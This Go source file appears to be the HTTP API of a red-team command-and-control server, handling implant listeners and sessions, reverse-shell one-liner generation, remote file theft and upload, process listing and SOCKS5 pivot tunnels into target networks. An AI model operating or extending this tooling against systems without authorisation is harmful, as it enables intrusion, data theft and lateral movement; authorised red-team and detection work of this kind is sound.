package server

import (
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"

	"github.com/Autumn-27/artex/c2"
	"github.com/Autumn-27/artex/db"
)

// --- C2 REST + SSE surface ---
//
// Thin transport layer over c2.Manager: listeners CRUD + start/stop, session
// listing, task enqueue/inspect/cancel, one-liner generation and the live event
// stream. Sensitive columns (encryption_key, implant_token) never serialize
// (json:"-"); the manager is unavailable (no PG) → 503 c2_disabled.

// c2mgr returns the engine's C2 manager or writes the 503 and returns nil.
func (s *Server) c2mgr(w http.ResponseWriter) *c2.Manager {
	m := s.m.C2()
	if m == nil {
		writeErr(w, 503, "c2_disabled")
		return nil
	}
	return m
}

// c2Error maps a *c2.CommonError to its HTTP status; other errors → 500.
func c2Error(w http.ResponseWriter, err error) {
	var ce *c2.CommonError
	if errors.As(err, &ce) {
		writeErr(w, ce.HTTP, ce.Message)
		return
	}
	writeErr(w, 500, err.Error())
}

// --- listeners ---

func (s *Server) c2ListListeners(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	listeners, err := m.DB().ListC2Listeners()
	if err != nil {
		c2Error(w, err)
		return
	}
	// annotate with the in-memory truth: a crash leaves stale DB rows
	type row struct {
		*db.C2Listener
		Running bool `json:"running"`
	}
	out := make([]row, 0, len(listeners))
	for _, l := range listeners {
		out = append(out, row{l, m.IsListenerRunning(l.ID)})
	}
	writeJSON(w, 200, map[string]any{"listeners": out})
}

func (s *Server) c2CreateListener(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	var req struct {
		Name          string `json:"name"`
		Type          string `json:"type"`
		BindHost      string `json:"bind_host"`
		BindPort      int    `json:"bind_port"`
		CallbackHost  string `json:"callback_host"`
		CallbackPort  int    `json:"callback_port"`
		CallbackScheme string `json:"callback_scheme"`
		Remark        string `json:"remark"`
	}
	if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, 1<<20)).Decode(&req); err != nil {
		writeErr(w, 400, "invalid JSON body")
		return
	}
	if strings.TrimSpace(req.Type) == "" {
		req.Type = string(c2.ListenerTypeTCPReverse)
	}
	l, err := m.CreateListener(c2.CreateListenerInput{
		Name:           req.Name,
		Type:           req.Type,
		BindHost:       req.BindHost,
		BindPort:       req.BindPort,
		CallbackHost:   req.CallbackHost,
		CallbackPort:   req.CallbackPort,
		CallbackScheme: req.CallbackScheme,
		Remark:         req.Remark,
	})
	if err != nil {
		c2Error(w, err)
		return
	}
	writeJSON(w, 200, l)
}

func (s *Server) c2StartListener(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	l, err := m.StartListener(r.PathValue("id"))
	if err != nil {
		c2Error(w, err)
		return
	}
	writeJSON(w, 200, l)
}

func (s *Server) c2StopListener(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	if err := m.StopListener(r.PathValue("id")); err != nil {
		c2Error(w, err)
		return
	}
	writeJSON(w, 200, map[string]any{"ok": true})
}

func (s *Server) c2DeleteListener(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	if err := m.DeleteListener(r.PathValue("id")); err != nil {
		c2Error(w, err)
		return
	}
	writeJSON(w, 200, map[string]any{"ok": true})
}

// --- sessions ---

func (s *Server) c2ListSessions(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	sessions, err := m.DB().ListC2Sessions(db.ListC2SessionsFilter{
		ListenerID: strings.TrimSpace(r.URL.Query().Get("listener_id")),
		Status:     strings.TrimSpace(r.URL.Query().Get("status")),
	})
	if err != nil {
		c2Error(w, err)
		return
	}
	if sessions == nil {
		sessions = []*db.C2Session{}
	}
	writeJSON(w, 200, map[string]any{"sessions": sessions})
}

// --- tasks ---

func (s *Server) c2ListTasks(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	q := r.URL.Query()
	tasks, err := m.DB().ListC2Tasks(db.ListC2TasksFilter{
		SessionID: strings.TrimSpace(q.Get("session_id")),
		Status:    strings.TrimSpace(q.Get("status")),
		Limit:     atoiDefault(q.Get("limit"), 100),
	})
	if err != nil {
		c2Error(w, err)
		return
	}
	if tasks == nil {
		tasks = []*db.C2Task{}
	}
	writeJSON(w, 200, map[string]any{"tasks": tasks})
}

func (s *Server) c2CreateTask(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	var req struct {
		SessionID string                 `json:"session_id"`
		TaskType  string                 `json:"task_type"`
		Payload   map[string]interface{} `json:"payload"`
		Source    string                 `json:"source"`
		Confirm   bool                   `json:"confirm"`
	}
	if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, 1<<20)).Decode(&req); err != nil {
		writeErr(w, 400, "invalid JSON body")
		return
	}
	// Dangerous types need the operator's explicit confirm flag (the UI asks
	// twice); the agent tool path has no way to set it.
	bypass := false
	if c2.IsDangerousTaskType(c2.TaskType(req.TaskType)) {
		if !req.Confirm {
			writeErr(w, 403, "dangerous task type: resend with confirm=true after operator confirmation")
			return
		}
		bypass = true
	}
	t, err := m.EnqueueTask(c2.EnqueueTaskInput{
		SessionID:       req.SessionID,
		TaskType:        c2.TaskType(req.TaskType),
		Payload:         req.Payload,
		Source:          strDefault(req.Source, "manual"),
		BypassDangerous: bypass,
	})
	if err != nil {
		c2Error(w, err)
		return
	}
	writeJSON(w, 200, t)
}

func (s *Server) c2GetTask(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	t, err := m.DB().GetC2Task(r.PathValue("id"))
	if err != nil {
		c2Error(w, err)
		return
	}
	if t == nil {
		writeErr(w, 404, "task not found")
		return
	}
	writeJSON(w, 200, t)
}

func (s *Server) c2CancelTask(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	if err := m.CancelTask(r.PathValue("id")); err != nil {
		c2Error(w, err)
		return
	}
	writeJSON(w, 200, map[string]any{"ok": true})
}

// --- one-liners ---

func (s *Server) c2Oneliner(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	var req struct {
		ListenerID string `json:"listener_id"`
		Kind       string `json:"kind"`
		Host       string `json:"host"`
		Port       int    `json:"port"`
	}
	if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, 1<<20)).Decode(&req); err != nil {
		writeErr(w, 400, "invalid JSON body")
		return
	}
	if strings.TrimSpace(req.Kind) == "" {
		req.Kind = string(c2.OnelinerBash)
	}
	if !c2.IsValidOnelinerKind(req.Kind) {
		writeErr(w, 400, "unsupported oneliner kind: "+req.Kind)
		return
	}
	// With a listener_id the host/port default from the listener (callback_host
	// first, bind_host as fallback); explicit fields win. curl_http also picks
	// up the listener's implant token and URL scheme.
	in := c2.OnelinerInput{Kind: c2.OnelinerKind(req.Kind), Host: req.Host, Port: req.Port}
	if id := strings.TrimSpace(req.ListenerID); id != "" {
		l, err := m.DB().GetC2Listener(id)
		if err != nil {
			c2Error(w, err)
			return
		}
		if l == nil {
			writeErr(w, 404, "listener not found")
			return
		}
		if strings.TrimSpace(req.Host) == "" {
			req.Host = c2.ResolveBeaconDialHost(l, "", c2.StdLogger(), l.ID)
		}
		if req.Port == 0 {
			req.Port = l.BindPort
		}
		in.Host, in.Port = req.Host, req.Port
		if cfg := parseListenerConfig(l); cfg != nil {
			if cfg.CallbackPort > 0 {
				in.Port = cfg.CallbackPort
				req.Port = cfg.CallbackPort
			}
		}
		if c2.OnelinerKind(req.Kind) == c2.OnelinerCurl {
			if c2.IsCallbackURL(in.Host) {
				// callback_host stored as a full CDN-fronted URL — use verbatim;
				// scheme/port overrides don't apply to an already-complete URL.
				in.HTTPBaseURL = strings.TrimRight(in.Host, "/")
			} else {
				scheme := ""
				if cfg := parseListenerConfig(l); cfg != nil {
					scheme = cfg.CallbackScheme
				}
				if scheme == "" {
					scheme = "http"
					if l.Type == string(c2.ListenerTypeHTTPSBeacon) {
						scheme = "https"
					}
				}
				in.HTTPBaseURL = fmt.Sprintf("%s://%s:%d", scheme, in.Host, in.Port)
				if scheme == "https" && in.Port == 443 {
					in.HTTPBaseURL = fmt.Sprintf("https://%s", in.Host) // canonical, no :443
				}
			}
			in.ImplantToken = l.ImplantToken
		}
	}
	cmd, err := c2.GenerateOneliner(in)
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{
		"oneliner": cmd,
		"kind":     req.Kind,
		"host":     req.Host,
		"port":     req.Port,
	})
}

// c2DownloadTask decodes a download/exec task's base64 result_text into a
// binary attachment (download tasks carry the file as base64 text).
func (s *Server) c2DownloadTask(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	t, err := m.DB().GetC2Task(r.PathValue("id"))
	if err != nil {
		c2Error(w, err)
		return
	}
	if t == nil {
		writeErr(w, 404, "task not found")
		return
	}
	if t.Status != string(c2.TaskSuccess) {
		writeErr(w, 409, "task not successful")
		return
	}
	data, err := base64.StdEncoding.DecodeString(strings.TrimSpace(t.ResultText))
	if err != nil {
		writeErr(w, 422, "result is not base64 (not a download task)")
		return
	}
	name := strings.TrimPrefix(t.ID, "t_") + ".bin"
	w.Header().Set("Content-Disposition", fmt.Sprintf("attachment; filename=%q", name))
	w.Header().Set("Content-Type", "application/octet-stream")
	_, _ = w.Write(data)
}

// --- events ---

func (s *Server) c2ListEvents(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	events, err := m.DB().ListC2Events(atoiDefault(r.URL.Query().Get("limit"), 100))
	if err != nil {
		c2Error(w, err)
		return
	}
	if events == nil {
		events = []*db.C2Event{}
	}
	writeJSON(w, 200, map[string]any{"events": events})
}

func (s *Server) c2StreamEvents(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	flusher, ok := w.(http.Flusher)
	if !ok {
		writeErr(w, 500, "streaming unsupported")
		return
	}
	tok := extractToken(r)
	if !s.sessionOK(tok) {
		writeErr(w, 401, "token is invalid or expired")
		return
	}
	w.Header().Set("Content-Type", "text/event-stream")
	w.Header().Set("Cache-Control", "no-cache")
	w.Header().Set("Connection", "keep-alive")
	w.Header().Set("X-Accel-Buffering", "no")

	sub := m.EventBus().Subscribe("api_"+r.RemoteAddr, 256,
		strings.TrimSpace(r.URL.Query().Get("session_id")),
		strings.TrimSpace(r.URL.Query().Get("category")), nil)
	defer m.EventBus().Unsubscribe(sub.ID)

	// recent history first, then the live tail
	events, _ := m.DB().ListC2Events(50)
	for i := len(events) - 1; i >= 0; i-- {
		b, _ := json.Marshal(events[i])
		fmt.Fprintf(w, "data: %s\n\n", b)
	}
	flusher.Flush()

	heartbeat := time.NewTicker(20 * time.Second)
	defer heartbeat.Stop()
	for {
		select {
		case <-r.Context().Done():
			return
		case <-heartbeat.C:
			fmt.Fprint(w, ": keepalive\n\n")
			flusher.Flush()
		case e, ok := <-sub.Ch:
			if !ok {
				return
			}
			b, _ := json.Marshal(e)
			fmt.Fprintf(w, "data: %s\n\n", b)
			flusher.Flush()
		}
	}
}

// parseListenerConfig decodes a listener's config_json (nil on error/empty).
func parseListenerConfig(l *db.C2Listener) *c2.ListenerConfig {
	if l == nil || l.ConfigJSON == "" {
		return nil
	}
	cfg := &c2.ListenerConfig{}
	if err := json.Unmarshal([]byte(l.ConfigJSON), cfg); err != nil {
		return nil
	}
	return cfg
}

// strDefault mirrors the c2 package's strOr for request defaults.
func strDefault(v, def string) string {
	if strings.TrimSpace(v) == "" {
		return def
	}
	return v
}

// --- session-scoped operator endpoints (synchronous task helpers) ---
//
// Each call = enqueue + wait for the beacon's answer, so the file browser and
// process view get plain request/response semantics. Latency floor is one
// beacon cycle (default sleep 5s).

// requireLiveSession loads a session and insists it is not dead/killed.
func (s *Server) requireLiveSession(m *c2.Manager, id string) (*db.C2Session, error) {
	sess, err := m.DB().GetC2Session(id)
	if err != nil {
		return nil, err
	}
	if sess == nil {
		return nil, c2.ErrSessionNotFound
	}
	if sess.Status == string(c2.SessionDead) || sess.Status == string(c2.SessionKilled) {
		return nil, &c2.CommonError{Code: "session_inactive", Message: "session is offline", HTTP: 409}
	}
	return sess, nil
}

func taskOutcome(t *db.C2Task) error {
	if t.Status != string(c2.TaskSuccess) {
		msg := t.Error
		if msg == "" {
			msg = "task " + t.Status
		}
		return &c2.CommonError{Code: "task_failed", Message: msg, HTTP: 500}
	}
	return nil
}

// c2SessionFiles lists a directory on the target (structured entries).
func (s *Server) c2SessionFiles(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	sess, err := s.requireLiveSession(m, r.PathValue("id"))
	if err != nil {
		c2Error(w, err)
		return
	}
	path := strings.TrimSpace(r.URL.Query().Get("path"))
	if path == "" {
		path = "."
	}
	task, err := m.RunTaskSync(sess.ID, c2.TaskTypeListDir, map[string]interface{}{"path": path}, 90*time.Second)
	if err != nil {
		c2Error(w, err)
		return
	}
	if err := taskOutcome(task); err != nil {
		c2Error(w, err)
		return
	}
	entries := c2.ParseFindEntries(task.ResultText)
	if entries == nil {
		entries = []c2.DirEntry{}
	}
	writeJSON(w, 200, map[string]any{"path": path, "entries": entries})
}

// c2SessionDownload pulls a file from the target and streams it as attachment.
func (s *Server) c2SessionDownload(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	sess, err := s.requireLiveSession(m, r.PathValue("id"))
	if err != nil {
		c2Error(w, err)
		return
	}
	path := strings.TrimSpace(r.URL.Query().Get("path"))
	if path == "" {
		writeErr(w, 400, "path is required")
		return
	}
	task, err := m.RunTaskSync(sess.ID, c2.TaskTypeDownload, map[string]interface{}{"remote_path": path}, 120*time.Second)
	if err != nil {
		c2Error(w, err)
		return
	}
	if err := taskOutcome(task); err != nil {
		c2Error(w, err)
		return
	}
	data, err := base64.StdEncoding.DecodeString(strings.TrimSpace(task.ResultText))
	if err != nil {
		writeErr(w, 422, "result is not base64 — remote read failed?")
		return
	}
	name := path
	if i := strings.LastIndexAny(name, "/\\"); i >= 0 {
		name = name[i+1:]
	}
	if name == "" {
		name = "download.bin"
	}
	w.Header().Set("Content-Disposition", fmt.Sprintf("attachment; filename=%q", name))
	w.Header().Set("Content-Type", "application/octet-stream")
	_, _ = w.Write(data)
}

// c2SessionUpload pushes a file to the target through the upload task channel
// (base64 payload, ≤512 KiB enforced at enqueue).
func (s *Server) c2SessionUpload(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	sess, err := s.requireLiveSession(m, r.PathValue("id"))
	if err != nil {
		c2Error(w, err)
		return
	}
	var req struct {
		Path       string `json:"path"`
		ContentB64 string `json:"content_b64"`
	}
	if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, 2<<20)).Decode(&req); err != nil {
		writeErr(w, 400, "invalid JSON body")
		return
	}
	if strings.TrimSpace(req.Path) == "" || strings.TrimSpace(req.ContentB64) == "" {
		writeErr(w, 400, "path and content_b64 are required")
		return
	}
	data, err := base64.StdEncoding.DecodeString(req.ContentB64)
	if err != nil {
		writeErr(w, 400, "content_b64 is not valid base64")
		return
	}
	task, err := m.RunTaskSync(sess.ID, c2.TaskTypeUpload,
		map[string]interface{}{"remote_path": req.Path, "content_b64": req.ContentB64}, 90*time.Second)
	if err != nil {
		c2Error(w, err)
		return
	}
	if err := taskOutcome(task); err != nil {
		c2Error(w, err)
		return
	}
	writeJSON(w, 200, map[string]any{"ok": true, "path": req.Path, "size": len(data)})
}

// c2SessionFileDelete removes ONE file (rm -f) on the target. Directories are
// refused — recursive deletes belong behind the approval wiring.
func (s *Server) c2SessionFileDelete(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	sess, err := s.requireLiveSession(m, r.PathValue("id"))
	if err != nil {
		c2Error(w, err)
		return
	}
	path := strings.TrimSpace(r.URL.Query().Get("path"))
	if path == "" || strings.HasSuffix(path, "/") || strings.Contains(path, "..") {
		writeErr(w, 400, "path must name a single file")
		return
	}
	task, err := m.RunTaskSync(sess.ID, c2.TaskTypeFileDelete, map[string]interface{}{"path": path}, 90*time.Second)
	if err != nil {
		c2Error(w, err)
		return
	}
	if err := taskOutcome(task); err != nil {
		c2Error(w, err)
		return
	}
	writeJSON(w, 200, map[string]any{"ok": true, "path": path})
}

// c2SessionProcesses runs ps on the target and returns parsed rows.
func (s *Server) c2SessionProcesses(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	sess, err := s.requireLiveSession(m, r.PathValue("id"))
	if err != nil {
		c2Error(w, err)
		return
	}
	task, err := m.RunTaskSync(sess.ID, c2.TaskTypePs, map[string]interface{}{}, 90*time.Second)
	if err != nil {
		c2Error(w, err)
		return
	}
	if err := taskOutcome(task); err != nil {
		c2Error(w, err)
		return
	}
	rows := c2.ParseProcessList(task.ResultText)
	if rows == nil {
		rows = []c2.ProcessRow{}
	}
	writeJSON(w, 200, map[string]any{"processes": rows, "raw": task.ResultText})
}

// --- session management (note / sleep / kill / delete / prune) ---

func (s *Server) c2SessionNote(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	var req struct {
		Note string `json:"note"`
	}
	if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, 1<<20)).Decode(&req); err != nil {
		writeErr(w, 400, "invalid JSON body")
		return
	}
	if err := m.SetSessionNote(r.PathValue("id"), strings.TrimSpace(req.Note)); err != nil {
		c2Error(w, err)
		return
	}
	writeJSON(w, 200, map[string]any{"ok": true})
}

func (s *Server) c2SessionSleep(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	var req struct {
		SleepSeconds  int `json:"sleep_seconds"`
		JitterPercent int `json:"jitter_percent"`
	}
	if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, 1<<20)).Decode(&req); err != nil {
		writeErr(w, 400, "invalid JSON body")
		return
	}
	if err := m.SetSessionSleep(r.PathValue("id"), req.SleepSeconds, req.JitterPercent); err != nil {
		c2Error(w, err)
		return
	}
	writeJSON(w, 200, map[string]any{"ok": true})
}

func (s *Server) c2SessionKill(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	if err := m.KillSession(r.PathValue("id")); err != nil {
		c2Error(w, err)
		return
	}
	writeJSON(w, 200, map[string]any{"ok": true})
}

func (s *Server) c2SessionDelete(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	if err := m.DeleteSession(r.PathValue("id")); err != nil {
		c2Error(w, err)
		return
	}
	writeJSON(w, 200, map[string]any{"ok": true})
}

func (s *Server) c2SessionsPrune(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	n, err := m.PruneDeadSessions()
	if err != nil {
		c2Error(w, err)
		return
	}
	writeJSON(w, 200, map[string]any{"removed": n})
}

// --- intranet tunnels (SOCKS5 per session) ---

func (s *Server) c2TunnelStart(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	sess, err := s.requireLiveSession(m, r.PathValue("id"))
	if err != nil {
		c2Error(w, err)
		return
	}
	// optional {"port": 1080…1089}; 0/absent = auto-pick first free
	var body struct {
		Port int `json:"port"`
	}
	if r.Body != nil {
		_ = json.NewDecoder(io.LimitReader(r.Body, 512)).Decode(&body)
	}
	tm := s.m.Tunnels()
	prev := tm.Instance(sess.ID)
	if body.Port != 0 && prev != nil && prev.SocksPort != body.Port {
		// explicit port change: tear the old instance down (a fresh token and
		// bootstrap follow below)
		_ = tm.StopTunnel(sess.ID)
		prev = nil
	}
	inst, err := tm.StartTunnel(sess.ID, body.Port)
	if err != nil {
		writeErr(w, 409, err.Error())
		return
	}
	// figure the public base URL for bootstrap: the listener's callback config
	// (CDN-fronted c2 hostname) when available, else the request origin.
	base := ""
	if l, lerr := m.DB().GetC2Listener(sess.ListenerID); lerr == nil && l != nil {
		if host := c2.ResolveBeaconDialHost(l, "", c2.StdLogger(), l.ID); host != "" {
			if !strings.HasPrefix(host, "http://") && !strings.HasPrefix(host, "https://") {
				if l.Type == string(c2.ListenerTypeHTTPSBeacon) {
					host = "https://" + host
				} else {
					host = "http://" + host
				}
			}
			base = host
		}
	}
	if base == "" {
		scheme := "http"
		if r.TLS != nil {
			scheme = "https"
		}
		base = fmt.Sprintf("%s://%s", scheme, r.Host)
	}
	cmd := c2.BootstrapTunnelCommand(base, inst.Token, sess.OS, sess.Arch)
	if prev == nil { // only a freshly created instance needs its client pushed
		if _, err := m.EnqueueTask(c2.EnqueueTaskInput{
			SessionID: sess.ID,
			TaskType:  c2.TaskTypeExec,
			Payload:   map[string]interface{}{"command": cmd, "timeout_seconds": float64(180)},
			Source:    "manual",
		}); err != nil {
			_ = tm.StopTunnel(sess.ID)
			c2Error(w, err)
			return
		}
	}
	writeJSON(w, 200, s.tunnelInfo(inst))
}

// tunnelInfo renders the operator-facing tunnel descriptor: SOCKS address,
// RFC1929 credentials, client attach state.
func (s *Server) tunnelInfo(inst *c2.TunnelInstance) map[string]any {
	host := c2.DetectExternalIP()
	if host == "" {
		host = "127.0.0.1"
	}
	return map[string]any{
		"port":        inst.SocksPort,
		"public_host": host,
		"username":    c2.SocksAuthUsername,
		"password":    inst.Token,
		"socks_addr":  fmt.Sprintf("%s:%d", host, inst.SocksPort),
		"token":       inst.Token,
		"attached":    inst.Attached(),
	}
}

// c2TunnelStatus reports the live tunnel for a session (404 when none) so the
// UI can restore state across reloads — tunnels outlive page views.
func (s *Server) c2TunnelStatus(w http.ResponseWriter, r *http.Request) {
	if inst := s.m.Tunnels().Instance(r.PathValue("id")); inst != nil {
		writeJSON(w, 200, s.tunnelInfo(inst))
		return
	}
	writeErr(w, 404, "no tunnel for this session")
}

func (s *Server) c2TunnelStop(w http.ResponseWriter, r *http.Request) {
	m := s.c2mgr(w)
	if m == nil {
		return
	}
	if _, err := s.requireLiveSession(m, r.PathValue("id")); err != nil {
		c2Error(w, err)
		return
	}
	if err := s.m.Tunnels().StopTunnel(r.PathValue("id")); err != nil {
		writeErr(w, 404, err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{"ok": true})
}

// c2TunnelWS is the client's websocket entry (token-gated; NOT JWT — the
// client on the target has no panel token).
func (s *Server) c2TunnelWS(w http.ResponseWriter, r *http.Request) {
	token := strings.TrimSpace(r.Header.Get("X-Tunnel-Token"))
	if token == "" {
		token = strings.TrimSpace(r.URL.Query().Get("token"))
	}
	inst := s.m.Tunnels().FindByToken(token)
	if inst == nil {
		writeErr(w, 404, "unknown tunnel token")
		return
	}
	s.m.Tunnels().AttachWS(inst, w, r)
}

// c2TunnelClient serves the cross-compiled artex-tunnel binary (token-gated).
func (s *Server) c2TunnelClient(w http.ResponseWriter, r *http.Request) {
	token := strings.TrimSpace(r.Header.Get("X-Tunnel-Token"))
	if token == "" {
		token = strings.TrimSpace(r.URL.Query().Get("token"))
	}
	if s.m.Tunnels().FindByToken(token) == nil {
		writeErr(w, 404, "unknown tunnel token")
		return
	}
	name, data, err := s.m.Tunnels().ClientBinary(r.URL.Query().Get("goos"), r.URL.Query().Get("goarch"))
	if err != nil {
		writeErr(w, 404, err.Error())
		return
	}
	w.Header().Set("Content-Disposition", fmt.Sprintf("attachment; filename=%q", name))
	w.Header().Set("Content-Type", "application/octet-stream")
	_, _ = w.Write(data)
}
